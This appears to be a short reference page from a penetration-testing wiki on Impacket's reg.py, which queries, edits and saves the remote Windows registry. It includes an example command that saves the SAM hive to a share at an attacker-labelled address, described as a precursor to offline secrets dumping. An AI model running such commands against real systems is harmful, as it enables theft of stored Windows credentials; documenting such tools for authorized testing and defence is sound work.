---
authors: ShutdownRepo
category: impacket
---

# reg.py

[reg.py](https://github.com/fortra/impacket/blob/master/examples/reg.py) manipulates the remote Windows registry over MS-RRP: query, add, delete values and save hives. Saving the `SAM`/`SYSTEM`/`SECURITY` hives remotely is a common precursor to offline [secrets dumping](https://www.thehacker.recipes/ad/movement/credentials/dumping/sam-and-lsa-secrets).

## Commons

<!--@include: ./_auth-options.md-->

## Specificities

* sub-commands `query`, `add`, `delete`, `save` each take `-keyName ROOT\path`.
* `query`: `-v NAME`, `-ve`, `-s` (recursive).
* `add`: `-v NAME -vt TYPE -vd DATA`, `--persistent`.
* `save -o \\attacker\share`: export a hive to a UNC path.
* `-target-ip`, `-port` (`139`/`445`).

```bash
# Read a registry value
reg.py 'DOMAIN/administrator:password@target' query -keyName 'HKLM\SYSTEM\CurrentControlSet\Control\Lsa' -v 'RunAsPPL'
```

```bash
# Save the SAM hive to a share
reg.py 'DOMAIN/administrator:password@target' save -keyName 'HKLM\SAM' -o '\\10.0.0.1\share'
```
